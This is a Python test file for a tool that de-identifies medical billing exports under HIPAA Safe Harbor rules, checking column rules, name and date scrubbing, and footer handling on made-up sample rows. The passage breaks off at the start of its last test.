"""The de-identifier's promises.

1. The Safe Harbor rules hold on the sample: no patient name, phone, member ID or encounter number survives, every
   date is a year, ages over 89 read 90+, days to pay match the original dates, and the key maps codes back.
2. The page makes no network request during a full run (choose a report, change a column, save all three files)
   or for a few seconds after, and a control run proves the recorder would catch one.
3. The page and the script write byte-identical files from the same input (CSV, Excel and an edge-case file).
"""
import base64, csv, io, os, re, subprocess, sys
from datetime import date, timedelta
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
PAGE = ROOT / 'deidentify.html'
SAMPLE = ROOT / 'sample-data' / 'deid'
SAMPLE_CSV = SAMPLE / 'sample-cpt-payment-report.csv'
SAMPLE_XLSX = SAMPLE / 'sample-cpt-payment-report.xlsx'
SETTLE_MS = 3000
sys.path.insert(0, str(ROOT))
import deidentify as di  # noqa: E402


def outputs(path, seed=11, **kw):
    return di.run(path.name, path.read_bytes(), kw.get('overrides'), seed)


def table(text):
    return list(csv.reader(io.StringIO(text, newline='')))


# ---------- 1. the rules ----------
def test_headers_from_a_real_payment_export_are_read_right():
    """The column names of a NextGen CPT payment report export."""
    got = {h: di.classify(h)[0] for h in ['Enc#', 'Payer Name', 'DOS', 'CPT', 'Billed Amt', 'Aprv Amt', 'Alwd Amt', 'Tran Dt',
                                          'Pay Amt', 'Source', 'Sv It Desc', 'Unit Price', 'Fin Class', 'Enc Referring']}
    assert got == {'Enc#': 'code', 'Payer Name': 'keep', 'DOS': 'year', 'CPT': 'keep', 'Billed Amt': 'keep', 'Aprv Amt': 'keep',
                   'Alwd Amt': 'keep', 'Tran Dt': 'year', 'Pay Amt': 'keep', 'Source': 'keep', 'Sv It Desc': 'drop',
                   'Unit Price': 'keep', 'Fin Class': 'keep', 'Enc Referring': 'keep'}


@pytest.mark.parametrize('header,action', [
    ('Patient Name', 'drop'), ('Patient', 'drop'), ('Guarantor', 'drop'), ('DOB', 'drop'), ('Pt Phone', 'drop'),
    ('Address 1', 'drop'), ('Zip', 'drop'), ('SSN', 'drop'), ('Email', 'drop'), ('Notes', 'drop'), ('Service Month', 'drop'),
    ('Mystery Field', 'drop'), ('Member ID', 'code'), ('Insurance ID', 'code'), ('Claim #', 'code'), ('Acct No', 'code'),
    ('MRN', 'code'), ('Check Number', 'code'), ('Prior Auth', 'code'), ('Patient Balance', 'keep'), ('Claim Status', 'keep'),
    ('Account Balance', 'keep'), ('Check Amount', 'keep'), ('Rendering Provider', 'keep'), ('Provider NPI', 'keep'),
    ('Paid Date', 'year'), ('Service From', 'year'), ('Age', 'age'), ('Modifier', 'keep'), ('CARC', 'keep'),
    ('PatientDOB', 'drop'), ('DateOfBirth', 'drop'), ('Birthday', 'drop'), ('Transfer From', 'drop'), ('Subscriber Name', 'drop'),
    ('Facility Name', 'keep'), ('Posted', 'year')])
def test_header_rules(header, action):
    assert di.classify(header)[0] == action


def test_sample_meets_safe_harbor():
    f = outputs(SAMPLE_CSV)
    out = table(pick(f, '-deidentified.csv'))
    head, rows = out[0], out[1:]
    text = pick(f, '-deidentified.csv')
    original = SAMPLE_CSV.read_text()
    assert len(rows) == 63
    for gone in ('Patient Name', 'Notes', 'Pt Phone', 'Remark', 'Sv It Desc'):
        assert gone not in head
    assert 'SAMPLE PATIENT' not in text and 'SMP' not in text and '(805)' not in text and '805-555' not in text
    payers = {r[head.index('Payer Name')] for r in rows}
    assert {'SAMPLE PLAN B EFF [date]', 'SAMPLE PLAN D EFF [date]', 'SAMPLE PLAN C MBR M[number]',
            'SAMPLE PLAN B GUAR [name]', 'SAMPLE PLAN C GRP OCT 92134', 'SAMPLE PLAN B REF 7[date]'} <= payers
    assert '2048193' not in text and 'JAN2026' not in text and '14.Mar' not in text and 'SAMPLEPATIENT' not in text
    assert '03/14/2026' not in text
    encs = set(re.findall(r'\b441[0-9]{4}\b', original))
    assert encs and not any(e in text for e in encs), 'an encounter number survived'
    assert not re.search(r'[0-9]{1,2}/[0-9]{1,2}/[0-9]{2,4}', text), 'a full date survived'
    assert {r[head.index('DOS')] for r in rows} <= {'2025', '2026'}
    assert 'Tran Dt' not in head, 'a payment year beside days-to-pay could narrow down the service date'
    ages = {r[head.index('Age')] for r in rows}
    assert '90+' in ages and '92' not in ages
    kept = table(pick(outputs(SAMPLE_CSV, overrides={'Remark': 'keep'}), '-deidentified.csv'))
    assert {r[kept[0].index('Remark')] for r in kept[1:]} >= {'Resubmitted [date], called [phone]', 'Paid as billed'}
    assert all(re.fullmatch(r'V[0-9]{4}', r[0]) for r in rows) and all(re.fullmatch(r'K[0-9]{4}', r[head.index('Member ID')]) for r in rows)
    assert rows == sorted(rows, key=lambda r: r[0]), 'rows are grouped by the random code, not in their original order'


def test_days_to_pay_and_the_key_match_the_original():
    f = outputs(SAMPLE_CSV)
    out = table(pick(f, '-deidentified.csv'))
    head, rows = out[0], out[1:]
    key = {r[2]: r[1] for r in table(pick(f, '-visit-code-key.csv'))[1:] if r[0] == 'Enc#'}
    orig = table(SAMPLE_CSV.read_text())
    oh = orig[3]
    by_enc = {r[0]: r for r in orig[4:]}
    d = lambda s: date(int(s[6:]), int(s[:2]), int(s[3:5]))
    assert head[-1] == 'Days from DOS to Tran Dt'
    for r in rows:
        o = by_enc[key[r[0]]]
        assert int(r[-1]) == (d(o[oh.index('Tran Dt')]) - d(o[oh.index('DOS')])).days
        assert r[head.index('DOS')] == o[oh.index('DOS')][6:]


def nextgen_file():
    """The exact header of a NextGen CPT payment report, header in row 1, Excel-style text dates, a blank row,
    a grand-total row and a printed-by footer, as a report straight out of the system might have."""
    lines = ['Enc#,Payer Name,DOS,CPT,Billed Amt,Aprv Amt,Alwd Amt,Tran Dt,Pay Amt,Source,Sv It Desc,Unit Price,Fin Class,Enc Referring']
    for n in range(40):
        dos = date(2025, 12, 20) + timedelta(days=n * 3)
        pay = dos + timedelta(days=5 + n % 20)
        lines.append('%d,SAMPLE PLAN %s,%s,99214,225.00,130.10,130.10,%s,130.10,ERA,"OFFICE O/P EST MOD 30 MIN",225.00,%s,SAMPLE PROVIDER %s'
                     % (5500000 + n * 11, 'AB'[n % 2], dos.strftime('%m/%d/%Y'), pay.strftime('%m/%d/%Y'),
                        'Commercial' if n % 2 else 'Medicare', 'ONE MD' if n % 3 else 'TWO PA'))
    lines += ['', ',Grand Total,,,9000.00,5204.00,5204.00,,5204.00,,,,,', 'Printed 11/21/2026 by SAMPLE USER,,,,,,,,,,,,,']
    return 'CPT Payment Report 11-21-2025 to 11-20-2026.csv', ('\r\n'.join(lines) + '\r\n').encode()


def test_nextgen_report_as_is():
    name, data = nextgen_file()
    f = di.run(name, data, seed=7)
    stem = 'CPT Payment Report 11-21-2025 to 11-20-2026'
    out = table(pick(f, '-deidentified.csv'))
    head, rows = out[0], out[1:]
    assert head == ['Enc#', 'Payer Name', 'DOS', 'CPT', 'Billed Amt', 'Aprv Amt', 'Alwd Amt', 'Pay Amt', 'Source',
                    'Unit Price', 'Fin Class', 'Enc Referring', 'Days from DOS to Tran Dt']
    assert '- Sv It Desc: dropped (free text, which can hold names).' in pick(f, '-deid-record.txt')
    text = pick(f, '-deidentified.csv')
    assert not re.search(r'55[0-9]{5}', text) and not re.search(r'[0-9]{1,2}/[0-9]{1,2}/[0-9]{2,4}', text)
    assert 'SAMPLE USER' not in text
    assert {r[2] for r in rows if r[2]} <= {'2025', '2026'}
    assert len([r for r in rows if r[-1]]) == 40 and {int(r[-1]) for r in rows if r[-1]} == set(range(5, 25))
    assert len(rows) == 40 and not any('Total' in ''.join(r) for r in rows), 'the grand total and footer rows are left out'
    record = pick(f, '-deid-record.txt')
    assert '- Tran Dt: dropped (a second date.' in record
    assert '2 rows under it left out (lines that fill fewer than half of the columns most lines fill, such as totals' in record
    key = table(pick(f, '-visit-code-key.csv'))
    assert len(key) == 1 + 40 and key[0] == ['column', 'original value', 'visit code']


def test_excel_and_csv_give_the_same_copy():
    a, b = outputs(SAMPLE_CSV), outputs(SAMPLE_XLSX)
    assert pick(a, '-deidentified.csv') == pick(b, '-deidentified.csv')
    assert 'Input: an Excel (.xlsx) file, its first visible sheet.' in pick(b, '-deid-record.txt')
    assert 'CPT Payment Report' not in pick(b, '-deid-record.txt'), 'the sheet name stays out of the record'


def test_record_and_overrides():
    rec = pick(outputs(SAMPLE_CSV), '-deid-record.txt')
    assert '3 rows above it left out' in rec and '- Notes: dropped (free text, which can hold names).' in rec
    assert '1. Names: dropped: Patient Name.' in rec and '4-5. Phone and fax numbers: dropped: Pt Phone.' in rec
    f = outputs(SAMPLE_CSV, overrides={'Notes': 'keep', 'Remark': 'drop'})
    head = table(pick(f, '-deidentified.csv'))[0]
    assert 'Notes' in head and 'Remark' not in head
    assert '- Notes: kept. Set by hand.' in pick(f, '-deid-record.txt')
    assert '[date]' in pick(f, '-deidentified.csv'), 'kept notes still lose their dates'


def edge_file():
    """Made-up rows that exercise what the sample doesn't: no title rows, quoted fields with commas, quotes and line
    breaks, two-digit and ISO dates, an unreadable date, a free-text column with no telling header, a long number and
    an email inside kept text, a duplicate header, a blank header, and a blank row. Sample data."""
    lines = ['Account,Svc Date,Posted,Payer,Item Detail,Code,Code,,Amount',
             '"A-1",1/2/25,2025-02-01,"SAMPLE PLAN, X","Sample text, called ""desk"" re 4417733\nnext line",99213,25,x,10.00',
             '', 'A-2,13/45/2025,,SAMPLE PLAN Y,sample.person@example.com wrote back,99214,,y,"1,200.50"']
    lines += ['A-%d,03/0%d/2026,2026-04-0%d,SAMPLE PLAN Y,Sample free text line number %d with enough words in it,99213,,,5' % (n, n % 9 + 1, n % 9 + 1, n) for n in range(3, 26)]
    return ('edge.csv', ('﻿' + '\r\n'.join(lines) + '\r\n').encode('utf-8'))


def test_edge_cases():
    name, data = edge_file()
    f = di.run(name, data, None, 5)
    out = table(pick(f, '-deidentified.csv'))
    head, rows = out[0], out[1:]
    assert head == ['Account', 'Svc Date', 'Payer', 'Code', 'Code (2)', 'Amount', 'Days from Svc Date to Posted']
    rec = pick(f, '-deid-record.txt')
    assert '- Item Detail: dropped (free text, which can hold names).' in rec and '- Column 8: dropped (not recognized).' in rec
    assert '(1 not readable as a date, left blank)' in rec
    first = [r for r in rows if r[1] == '2025'][0]
    assert first[2] == 'SAMPLE PLAN, X' and first[-1] == '30'
    assert '3. Dates: cut to the year in Svc Date. Dropped beside the days column: Posted.' in rec
    f2 = di.run(name, data, {'Item Detail': 'keep'}, 5)
    t = pick(f2, '-deidentified.csv')
    assert '4417733' not in t and 'example.com' not in t and '[number]' in t and '[email]' in t


def review_file():
    """Made-up rows from the code review's cases: a title and blank row above a header with number buckets, all-digit
    identifiers and dates inside kept text, other date forms in text, and a date column whose header says nothing. Sample data."""
    lines = ['Sample Aging Report', '', 'Enc#,Payer,Current,30,60,90,Remark,Weird,Amount']
    remarks = ['123456789', '20260304', 'Resubmitted Mar 4, 2026', 'appeal 2026/03/04', 'seen 4-Mar-2026', 'called on 3/4',
               'Decreased 5 units', 'Paid as billed']
    for n in range(24):
        lines.append('%d,SAMPLE PLAN %s,10.00,0,0,0,"%s",03/0%d/1931,1234567' % (441000 + n, 'AB'[n % 2], remarks[n % 8], n % 9 + 1))
    return 'review.csv', ('\n'.join(lines) + '\n').encode()


def test_review_cases():
    name, data = review_file()
    assert table(pick(di.run(name, data, None, 3), '-deidentified.csv'))[0] == ['Enc#', 'Payer', 'Amount'], \
        'the bucket columns aren\'t recognized and Remark is free text, so they drop by default'
    f = di.run(name, data, {'Remark': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    head, rows = out[0], out[1:]
    assert head == ['Enc#', 'Payer', 'Remark', 'Amount']
    text = pick(f, '-deidentified.csv')
    assert not re.search(r'4410[0-9]{2}', text) and '123456789' not in text and '20260304' not in text and '1931' not in text
    remarks = {r[2] for r in rows}
    assert remarks == {'[number]', '[date]', 'Resubmitted [date]', 'appeal [date]', 'seen [date]', 'called on [date]',
                       'Decreased 5 units', 'Paid as billed'}
    assert {r[3] for r in rows} == {'1234567'}, 'whole numbers in an amount column pass through'
    assert 'could be birth dates' in pick(f, '-deid-record.txt')


FIRST = ['Zorvia', 'Ambrel', 'Quenna', 'Tobrin', 'Ilsevy', 'Marrek']
LAST = ['Quellwright', 'Tavisholt', 'Brennavar', 'Oskendale', 'Pirrowyn', 'Vashmere']
FREE_TEXT_HEADERS = ['Visit Reason', 'Description', 'Remarks', 'Plan', 'Provider Comments', 'Notes']
PAYER_VALUES = {'Payer': 'SAMPLE PLAN A', 'Insurance Plan': 'SAMPLE PPO', 'Plan Name': 'SAMPLE GOLD',
                'Payer Plan': 'SAMPLE PLAN A PPO'}


def name_leak_file():
    """Made-up rows where each patient's name is also typed into every free-text column, and a second made-up
    person is named in Notes. Short, repeated cells, so only the header rules decide. Sample data."""
    head = ['Enc#', 'Patient Name', 'CPT', 'Paid Amt'] + list(PAYER_VALUES) + FREE_TEXT_HEADERS
    lines = [','.join(head)]
    for n in range(12):
        first, last = FIRST[n % 6], LAST[n % 6]
        who = '%s %s' % (first, last)
        lines.append(','.join([str(7300 + n), '"%s, %s"' % (last.upper(), first.upper()), '99213', '80.00']
                              + list(PAYER_VALUES.values())
                              + ['f/u for %s' % who, '%s visit' % who, 'called %s re constructor' % first.lower(), '%s to return' % who,
                                 'saw %s' % who, 'Spoke with Bartholomew Finchwick about %s' % last]))
    return 'leak.csv', ('\n'.join(lines) + '\n').encode()


NAME_WORDS = re.compile('|'.join(FIRST + LAST + ['Bartholomew', 'Finchwick']), re.I)


@pytest.mark.parametrize('header', FREE_TEXT_HEADERS)
def test_free_text_columns_drop_a_patient_name(header):
    name, data = name_leak_file()
    f = di.run(name, data, None, 4)
    assert header not in table(pick(f, '-deidentified.csv'))[0]
    assert ('- %s: dropped (free text, which can hold names).' % header) in pick(f, '-deid-record.txt')
    assert not NAME_WORDS.search(pick(f, '-deidentified.csv')), 'a patient name survived'
    assert not NAME_WORDS.search(pick(f, '-deid-record.txt'))


@pytest.mark.parametrize('header', list(PAYER_VALUES))
def test_payer_columns_stay_for_the_payer_check(header):
    name, data = name_leak_file()
    out = table(pick(di.run(name, data, None, 4), '-deidentified.csv'))
    assert header in out[0]
    assert {r[out[0].index(header)] for r in out[1:]} == {PAYER_VALUES[header]}


@pytest.mark.parametrize('header,action', [
    ('Visit Reason', 'drop'), ('Reason', 'drop'), ('Description', 'drop'), ('Sv It Desc', 'drop'), ('Remarks', 'drop'),
    ('Remark', 'drop'), ('Denial Reason', 'drop'), ('Plan', 'drop'), ('Treatment Plan', 'drop'), ('Care Plan', 'drop'),
    ('Plan Notes', 'drop'), ('Provider Comments', 'drop'), ('Provider Notes', 'drop'), ('Insurance Notes', 'drop'),
    ('Payer Comments', 'drop'), ('Notes', 'drop'), ('Memo', 'drop'), ('Message', 'drop'), ('Narrative', 'drop'),
    ('Chief Complaint', 'drop'), ('Patient Provider Name', 'drop'), ('Patient Payer Name', 'drop'),
    ('Payer', 'keep'), ('Insurance Plan', 'keep'), ('Plan Name', 'keep'), ('Payer Plan', 'keep'), ('Plan Type', 'keep'),
    ('Health Plan', 'keep'), ('Plan ID', 'code'), ('Payer Name', 'keep'), ('Provider Name', 'keep'),
    ('Rendering Provider', 'keep'), ('Enc Referring', 'keep'), ('CPT', 'keep'), ('Claim Status', 'keep'),
    ('Reason Code', 'keep'), ('Remark Codes', 'keep'), ('Denial Code', 'keep'), ('Reason Code 1', 'keep'),
    ('Primary Plan', 'keep'), ('Secondary Plan', 'keep'), ('Note Code', 'drop'), ('Comment Code', 'drop'),
    ('Claim Detail ID', 'code'), ('Provider Cmnt', 'drop'), ('Proc Descrip', 'drop'), ('Denial Rsn', 'drop'),
    ('Service Summary', 'drop'), ('Provider Summary', 'drop'), ('Primary Care Plan', 'drop'), ('Reason Cd', 'keep'), ('Rsn Cds/Remarks', 'keep'), ('Adj Reason Cd', 'keep'),
    ('Rsn Cds/Remarks Desc', 'drop'), ('Reason Code Description', 'drop'), ('Care Plan Name', 'drop'),
    ('Claim Adjustment Reason Code', 'keep'), ('Claim Adj Reason Codes', 'keep'), ('Claim Reason Code', 'keep'),
    ('Payment Reason Code', 'keep'), ('Adj Reason Cd Amt', 'drop'), ('Reason Code Patient Name', 'drop'),
    ('Primary Treatment Plan', 'drop')])
def test_free_text_and_name_rules_come_before_provider_and_payer(header, action):
    assert di.classify(header)[0] == action


def test_a_free_text_column_kept_by_hand_loses_names():
    name, data = name_leak_file()
    f = di.run(name, data, {h: 'keep' for h in FREE_TEXT_HEADERS}, 4)
    text, rec = pick(f, '-deidentified.csv'), pick(f, '-deid-record.txt')
    out = table(text)
    assert all(h in out[0] for h in FREE_TEXT_HEADERS)
    assert not NAME_WORDS.search(text), 'a name survived in a column kept by hand'
    assert not NAME_WORDS.search(rec)
    assert {r[out[0].index('Notes')] for r in out[1:]} == {'Spoke with [name] about [name]'}
    assert {r[out[0].index('Visit Reason')] for r in out[1:]} == {'f/u for [name] [name]'}
    assert re.search(r'Inside kept columns, replaced: [0-9,]+ names\.', rec)
    assert {r[out[0].index('Payer')] for r in out[1:]} == {'SAMPLE PLAN A'}, 'payer columns are not scanned for names'


ACCENT_KEEP = {'Payer Desc': 'keep', 'Plan': 'keep', 'Notes': 'keep'}


def accent_file():
    """Made-up rows with accented patient names, a second made-up person named with an initial, title-case payer
    names under headers that drop by default, person columns that aren't names, and a header that is a built-in
    JavaScript key. Sample data."""
    lines = ['Enc#,Patient Name,Patient Type,Employer,Payer Desc,Plan,Notes,constructor']
    for n in range(6):
        last, first = [('Núñez', 'José'), ('Brénnavar', 'Zoë')][n % 2]
        lines.append('%d,"%s, %s",New,Sample Office Supply,Sample Health Gold,Sample Plan Part B,'
                     '"f/u for %s %s, new patient, office visit, spoke with Tobrin Q. Oskendale and T. Oskendale",x'
                     % (8100 + n, last, first, first, last))
    return 'accent.csv', ('\n'.join(lines) + '\n').encode('utf-8')


ACCENT_WORDS = re.compile('Núñez|José|Brénnavar|Zoë|Núñ|Brénn|Tobrin|Oskendale')


def test_names_with_accents_and_initials_go_and_payer_names_stay():
    name, data = accent_file()
    f = di.run(name, data, ACCENT_KEEP, 6)
    text, rec = pick(f, '-deidentified.csv'), pick(f, '-deid-record.txt')
    out = table(text)
    col = lambda h: {r[out[0].index(h)] for r in out[1:]}
    assert not ACCENT_WORDS.search(text) and not ACCENT_WORDS.search(rec)
    assert col('Notes') == {'f/u for [name] [name], new patient, office visit, spoke with [name] and [name]'}
    assert col('Payer Desc') == {'Sample Health Gold'} and col('Plan') == {'Sample Plan Part B'}
    checked = '- %s: kept. Set by hand. It would drop by default, so it was checked for names. Every name word ' \
              'found in the file\'s name columns became [name], in any alphabet. '
    assert checked % 'Payer Desc' + 'It names a payer or code, so its other capitalized words stay.' in rec
    assert checked % 'Notes' + 'So did any capitalized full name and any other word with a capital in it, except the ' \
        'first word of a sentence when only its first letter is a capital. Numbers of 4 or 5 digits became [number]. ' \
        'Other names can remain.' in rec
    assert 'Inside kept columns, replaced: 24 names.' in rec
    assert 'constructor' not in out[0]


NONAME_KEEP = {'Notes': 'keep', 'Service': 'keep'}


def noname_file():
    """Made-up rows: no patient name column, a code-named column the content rule drops, and capitalized names with
    a capital inside or a first letter past the Latin-1 range. Sample data."""
    lines = ['Enc#,Payer Name,Notes,Service']
    for n in range(24):
        lines.append('%d,SAMPLE PLAN A,"saw Sarah McQuellan, then Jana Šimkovar and Ian MacTavish",'
                     '"sample service line %d, written up by Tobrin Oskendale for review"' % (9100 + n, n))
    return 'noname.csv', ('\n'.join(lines) + '\n').encode('utf-8')


def test_kept_text_without_a_name_column_says_so_and_catches_more_name_shapes():
    name, data = noname_file()
    f = di.run(name, data, NONAME_KEEP, 2)
    text, rec = pick(f, '-deidentified.csv'), pick(f, '-deid-record.txt')
    assert not re.search('McQuellan|Šimkovar|MacTavish|Oskendale', text)
    assert '- Notes: kept. Set by hand. It would drop by default, so it was checked for names. No patient name column ' \
           'was found to check it against. Any capitalized full name in it became [name], and so did any other word ' \
           'with a capital in it, except the first word of a sentence when only its first letter is a capital. ' \
           'Numbers of 4 or 5 digits became [number]. Other names can remain.' in rec
    assert 'name word found in the file' not in rec

    sexed = 'Enc#,Patient Sex,Last Activity,Payer Name,Notes,Sv It Desc\n' + ''.join(
        '%d,F,called,SAMPLE PLAN A,zorvia called back,Office Visit Established\n' % (9300 + n) for n in range(3))
    g = di.run('sexed.csv', sexed.encode(), {'Notes': 'keep', 'Sv It Desc': 'keep'}, 2)
    assert 'zorvia called back' in pick(g, '-deidentified.csv'), 'no name column, so the lowercase name is not caught'
    assert 'Office Visit Established' in pick(g, '-deidentified.csv')
    grec = pick(g, '-deid-record.txt')
    assert 'No patient name column was found to check it against.' in grec and 'name word found in the file' not in grec
    assert '- Sv It Desc: kept. Set by hand. It would drop by default. No name check ran:' in grec
    assert '- Service: kept. Set by hand.' in rec, 'the content rule dropped it, so capitalized names are still checked'

    family = 'Enc#,Responsible Party,Notes\n' + ''.join('%d,"Vashmere, Marrek",aunt marrek vashmere called\n' % (9200 + n)
                                                     for n in range(3))
    out = pick(di.run('family.csv', family.encode(), {'Notes': 'keep'}, 2), '-deidentified.csv')
    assert 'marrek' not in out and 'vashmere' not in out


def test_no_header_row_stops():
    with pytest.raises(ValueError, match='column headers'):
        di.run('x.csv', b'1,2,3\n4,5,6\n', None, 1)


def test_excel_dates_inside_kept_columns_and_bad_serials():
    assert di.scrub(('46085', date(2026, 3, 4)), {}) == ('[date]', ())
    assert di.serial_ok('46085') and not di.serial_ok('99999999') and not di.serial_ok('1_000') and not di.serial_ok('nan')


def test_codes_hold_for_one_seed_whatever_else_changes():
    a = di.run(SAMPLE_CSV.name, SAMPLE_CSV.read_bytes(), None, 9)
    b = di.run(SAMPLE_CSV.name, SAMPLE_CSV.read_bytes(), {'Remark': 'drop', 'Notes': 'keep'}, 9)
    assert pick(a, '-visit-code-key.csv') == pick(b, '-visit-code-key.csv')


# ---------- leak paths filed December 2, 2026 (issues 16 to 26). Every name and row is made up. ----------
def pick(files, suffix):
    return next(v for k, v in files.items() if k.endswith(suffix))


def selfpay_file():
    """Made-up rows: a self-pay row whose payer cell carries a guarantor's name, plain self-pay rows, and payer names
    that must stay as they are. Sample data."""
    lines = ['Enc#,Payer Name,DOS,CPT,Pay Amt,Fin Class,Enc Referring']
    payers = ['"SELF PAY, QUELLWRIGHT ZORVIA"', 'SAMPLE PLAN A', 'SELF-PAY', 'Self Pay (Guarantor)', 'Sample Health of Texas',
              'Cash - Tavisholt Ambrel', 'Patient Responsibility', 'Private pay per Oskendale']
    for n, p in enumerate(payers * 3):
        lines.append('%d,%s,01/%02d/2026,99213,40.00,%s,SAMPLE PROVIDER ONE MD' % (7700 + n, p, n + 1,
                                                                                   'Self Pay' if n % 2 == 0 else 'Commercial'))
    return 'selfpay.csv', ('\n'.join(lines) + '\n').encode()


def test_16_self_pay_payer_cells_keep_only_self_pay():
    name, data = selfpay_file()
    f = di.run(name, data, None, 3)
    text, rec = pick(f, '-deidentified.csv'), pick(f, '-deid-record.txt')
    out = table(text)
    assert not re.search('QUELLWRIGHT|ZORVIA|Tavisholt|Ambrel|Oskendale', text, re.I)
    assert {r[out[0].index('Payer Name')] for r in out[1:]} == {
        'Self pay', 'SAMPLE PLAN A', 'SELF-PAY', 'Self Pay (Guarantor)', 'Sample Health of Texas', 'Patient Responsibility'}
    assert {r[out[0].index('Fin Class')] for r in out[1:]} == {'Self Pay', 'Commercial'}
    assert {r[out[0].index('Enc Referring')] for r in out[1:]} == {'SAMPLE PROVIDER ONE MD'}
    assert 'Inside kept columns, replaced: 9 self-pay payer cells with more words than self pay.' in rec


@pytest.mark.parametrize('header,action', [
    ('Payer Response', 'drop'), ('Staff Action', 'drop'), ('Payment Plan', 'drop'), ('Behavioral Health Plan', 'drop'),
    ('Service Info', 'drop'), ('Insurance Information', 'drop'), ('Pay Plan', 'drop'),
    ('Plan Payment', 'keep'), ('Health Plan', 'keep'), ('Insurance Plan', 'keep'), ('Plan Paid Amt', 'keep'),
    ('Payer Name', 'keep'), ('Source', 'keep'), ('Fin Class', 'keep'), ('Enc Referring', 'keep'), ('CPT', 'keep')])
def test_17_more_free_text_headers_drop(header, action):
    assert di.classify(header)[0] == action


def typed_file(n_rows):
    """Made-up rows: columns whose headers keep by default but whose cells are typed text with a made-up name,
    beside the kinds of column the payer check needs. Short exports, so no 20-row floor can help. Sample data."""
    lines = ['Enc#,Payer Name,CPT,Pay Amt,Status,Diagnosis,Service Line,Enc Referring']
    for n in range(n_rows):
        who = ['Zorvia Quellwright', 'Ambrel Tavisholt', 'Quenna Brennavar'][n % 3]
        lines.append('%d,SAMPLE PLAN %s,9921%d,40.00,"waiting on %s to call back %d",pt states %s fell at home,'
                     'f/u for %s,SAMPLE PROVIDER ONE MD' % (7800 + n, 'AB'[n % 2], n % 5, who, n, who.split()[0], who))
    return 'typed.csv', ('\n'.join(lines) + '\n').encode()


@pytest.mark.parametrize('n_rows', [3, 12, 30])
def test_17_20_typed_text_drops_at_any_size(n_rows):
    name, data = typed_file(n_rows)
    f = di.run(name, data, None, 3)
    text, rec = pick(f, '-deidentified.csv'), pick(f, '-deid-record.txt')
    assert table(text)[0] == ['Enc#', 'Payer Name', 'CPT', 'Pay Amt', 'Enc Referring']
    assert not re.search('Zorvia|Ambrel|Quenna|Quellwright', text)
    for h in ('Status', 'Diagnosis', 'Service Line'):
        assert '- %s: dropped (free text, which can hold names).' % h in rec


@pytest.mark.parametrize('header,action', [
    ('Insurance Guarantor', 'drop'), ('Insurance Holder Name', 'drop'), ('Ins Insured', 'drop'),
    ('Financial Responsible Party', 'drop'), ('Insurance Holder', 'drop'), ('Plan Subscriber Name', 'drop'),
    ('Third Party Payer', 'keep'), ('Patient Insurance', 'keep'), ('Pt Ins', 'keep'), ('Patient Payer', 'keep'),
    ('Insured ID', 'code'), ('Guarantor Balance', 'keep')])
def test_18_a_person_word_beside_a_payer_word_drops(header, action):
    assert di.classify(header)[0] == action


def letters_file():
    """Made-up rows: patient names in Vietnamese (composed and decomposed) and Cyrillic, a name in capitals, a single
    name and a lowercase name in a note. Sample data."""
    import unicodedata
    lines = ['Enc#,Patient Name,Notes']
    notes = ['f/u Thị Nguyễn', unicodedata.normalize('NFD', 'f/u Thị Nguyễn'), 'Иван Петров called',
             'SPOKE WITH MARREK VASHMERE', 'called Bartholomew back', 'ambrel tavisholt called']
    pts = ['"Nguyễn, Thị"', '"' + unicodedata.normalize('NFD', 'Nguyễn, Thị') + '"', '"Петров, Иван"',
           '"Quellwright, Zorvia"', '"Quellwright, Zorvia"', '"Quellwright, Zorvia"']
    for n, (p, t) in enumerate(zip(pts, notes)):
        lines.append('%d,%s,%s' % (7900 + n, p, t))
    return 'letters.csv', ('\n'.join(lines) + '\n').encode('utf-8')


def test_19_names_past_latin_and_names_in_capitals_go():
    name, data = letters_file()
    f = di.run(name, data, {'Notes': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    got = {r[out[0].index('Notes')] for r in out[1:]}
    assert got == {'f/u [name] [name]', '[name] [name] called', '[name] [name] [name] [name]', 'called [name] back',
                   'ambrel tavisholt called'}, got
    rec = pick(f, '-deid-record.txt')
    assert 'Every name word found in the file\'s name columns became [name], in any alphabet.' in rec


def test_20_the_content_rule_needs_no_20_rows():
    lines = ['Enc#,Payer Name,Service Line']
    for n in range(12):
        lines.append('%d,SAMPLE PLAN A,f/u for %s' % (8000 + n, ['Zorvia Quellwright', 'Ambrel Tavisholt', 'Ilsevy Pirrowyn',
                                                               'Tobrin Oskendale'][n % 4]))
    f = di.run('small.csv', ('\n'.join(lines) + '\n').encode(), None, 3)
    assert table(pick(f, '-deidentified.csv'))[0] == ['Enc#', 'Payer Name']


def _xlsx_with_sheet(sheet):
    import zipfile
    src = zipfile.ZipFile(io.BytesIO(SAMPLE_XLSX.read_bytes()))
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        for n in src.namelist():
            b = src.read(n)
            if n == 'xl/workbook.xml':
                b = b.replace(b'name="CPT Payment Report"', ('name="%s"' % sheet).encode())
            z.writestr(n, b)
    return buf.getvalue()


def test_21_file_and_sheet_names_stay_out_of_the_outputs():
    f = di.run('QUELLWRIGHT ZORVIA cpt payment report.csv', SAMPLE_CSV.read_bytes(), None, 3)
    assert sorted(f) == ['cpt-payment-report-deid-record.txt', 'cpt-payment-report-deidentified.csv',
                         'cpt-payment-report-visit-code-key.csv']
    assert not re.search('QUELLWRIGHT|ZORVIA', ''.join(f.values()), re.I)
    g = di.run('Zorvia statement.xlsx', _xlsx_with_sheet('QUELLWRIGHT Z'), None, 3)
    assert sorted(g) == ['export-deid-record.txt', 'export-deidentified.csv', 'export-visit-code-key.csv']
    assert not re.search('QUELLWRIGHT|ZORVIA', ''.join(g.values()), re.I)
    assert 'Input: an Excel (.xlsx) file, its first visible sheet.' in pick(g, '-deid-record.txt')
    assert 'Input: a CSV file.' in pick(f, '-deid-record.txt')


def footer_file():
    """Made-up rows in NextGen's column order with a payer column third, then a subtotal, a grand total, a printed-by
    line that names someone under the payer column, a page line and a one-cell footer. Sample data."""
    lines = ['Enc#,DOS,Payer Name,CPT,Pay Amt,Fin Class']
    for n in range(8):
        lines.append('%d,01/%02d/2026,SAMPLE PLAN %s,99213,40.00,Commercial' % (5600 + n, n + 1, 'AB'[n % 2]))
    lines += ['', ',,Subtotal for SAMPLE PLAN A,,160.00,', ',,Grand Total,,320.00,',
              ',,Printed by SAMPLE USER for QUELLWRIGHT Z,,,', 'Page 1 of 1,,,,,', ',,,,,Run by Tavisholt']
    return 'footer.csv', ('\n'.join(lines) + '\n').encode()


def test_22_total_and_footer_rows_are_left_out():
